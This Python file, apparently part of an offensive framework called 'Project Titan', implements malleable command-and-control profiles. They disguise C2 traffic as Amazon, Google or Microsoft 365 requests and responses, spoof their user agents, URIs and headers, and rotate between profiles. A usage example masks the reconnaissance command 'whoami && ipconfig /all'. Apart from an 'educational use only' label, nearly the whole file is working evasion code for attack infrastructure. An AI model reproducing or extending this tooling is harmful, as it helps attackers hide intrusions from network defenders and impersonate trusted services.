"""
Project Titan - Malleable C2 Profiles
======================================
Traffic masking profiles to make C2 traffic blend in with legitimate services.
Mimics: Amazon, Google, Microsoft traffic patterns.

EDUCATIONAL USE ONLY
"""

import json
import random
import base64

class MalleableProfile:
    """Base class for traffic masking profiles"""
    
    def __init__(self):
        self.name = "Generic"
        self.user_agents = []
        self.headers = {}
        self.uri_patterns = []
    
    def get_user_agent(self):
        return random.choice(self.user_agents)
    
    def get_uri(self):
        return random.choice(self.uri_patterns)
    
    def encode_data(self, data):
        """Encode C2 data to look like legitimate traffic"""
        return base64.b64encode(data.encode()).decode()
    
    def decode_data(self, encoded):
        """Decode data from masked traffic"""
        return base64.b64decode(encoded).decode()


class AmazonProfile(MalleableProfile):
    """Mimic Amazon AWS/Shopping traffic"""
    
    def __init__(self):
        super().__init__()
        self.name = "Amazon"
        self.user_agents = [
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36",
            "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/14.1.1 Safari/605.1.15"
        ]
        self.uri_patterns = [
            "/gp/product/ajax/ref=dp_aod_NEW_mbc",
            "/gp/item-dispatch/ref=dp_cecp_asin_wl",
            "/gp/cart/ajax-update-cart.html",
            "/api/recommendations/storefront",
            "/s/ref=nb_sb_noss"
        ]
        self.headers = {
            "Accept": "application/json, text/javascript, */*; q=0.01",
            "Accept-Language": "en-US,en;q=0.9",
            "X-Requested-With": "XMLHttpRequest",
            "Origin": "https://www.amazon.com"
        }
    
    def encode_data(self, data):
        """Encode data as fake Amazon product JSON"""
        encoded = base64.b64encode(data.encode()).decode()
        fake_response = {
            "productId": encoded[:20],
            "availability": "InStock",
            "price": {"amount": random.randint(10, 500), "currency": "USD"},
            "metadata": encoded[20:] if len(encoded) > 20 else "",
            "timestamp": random.randint(1600000000, 1700000000)
        }
        return json.dumps(fake_response)


class GoogleProfile(MalleableProfile):
    """Mimic Google services traffic"""
    
    def __init__(self):
        super().__init__()
        self.name = "Google"
        self.user_agents = [
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/92.0.4515.107 Safari/537.36"
        ]
        self.uri_patterns = [
            "/complete/search?q=",
            "/_/BrowserChannel/",
            "/gen_204?atyp=csi",
            "/maps/api/js",
            "/recaptcha/api2/anchor"
        ]
        self.headers = {
            "Accept": "*/*",
            "Accept-Encoding": "gzip, deflate, br",
            "Sec-Fetch-Site": "same-origin",
            "Sec-Fetch-Mode": "cors"
        }
    
    def encode_data(self, data):
        """Encode data as fake Google search suggestion response"""
        encoded = base64.b64encode(data.encode()).decode()
        # Google autocomplete format
        fake_response = f'["q",["{encoded[:30]}","{encoded[30:60] if len(encoded) > 30 else ""}"],["",""],{{"k":1}}]'
        return fake_response


class MicrosoftProfile(MalleableProfile):
    """Mimic Microsoft 365/Azure traffic"""
    
    def __init__(self):
        super().__init__()
        self.name = "Microsoft"
        self.user_agents = [
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36 Edg/91.0.864.59"
        ]
        self.uri_patterns = [
            "/owa/service.svc?action=GetConversationItems",
            "/OWA/pal/connector.svc",
            "/api/v1.0/me/messages",
            "/myanalyticsapi/api/v1/",
            "/_api/web/lists"
        ]
        self.headers = {
            "Accept": "application/json",
            "Authorization": "Bearer eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiIs...",  # Fake token
            "Content-Type": "application/json; odata=verbose"
        }
    
    def encode_data(self, data):
        """Encode data as fake Office 365 API response"""
        encoded = base64.b64encode(data.encode()).decode()
        fake_response = {
            "@odata.context": "https://outlook.office.com/api/v2.0/$metadata#Me/Messages",
            "value": [
                {
                    "Id": encoded[:40],
                    "Subject": "Re: Project Update",
                    "BodyPreview": encoded[40:] if len(encoded) > 40 else "",
                    "IsRead": True
                }
            ]
        }
        return json.dumps(fake_response)


# ==================== PROFILE MANAGER ====================
class ProfileManager:
    """Manage and rotate between different traffic profiles"""
    
    PROFILES = {
        "amazon": AmazonProfile,
        "google": GoogleProfile,
        "microsoft": MicrosoftProfile
    }
    
    def __init__(self, profile_name="amazon"):
        self.current_profile = self.PROFILES.get(profile_name, AmazonProfile)()
    
    def rotate(self):
        """Switch to a random different profile"""
        available = [p for p in self.PROFILES.values() if not isinstance(self.current_profile, p)]
        self.current_profile = random.choice(available)()
        return self.current_profile.name
    
    def get(self):
        return self.current_profile


# ==================== USAGE EXAMPLE ====================
if __name__ == "__main__":
    manager = ProfileManager("amazon")
    profile = manager.get()
    
    # Encode some C2 data
    secret_command = "whoami && ipconfig /all"
    masked = profile.encode_data(secret_command)
    
    print(f"[*] Profile: {profile.name}")
    print(f"[*] User-Agent: {profile.get_user_agent()}")
    print(f"[*] URI: {profile.get_uri()}")
    print(f"[*] Masked Data:\n{masked}")
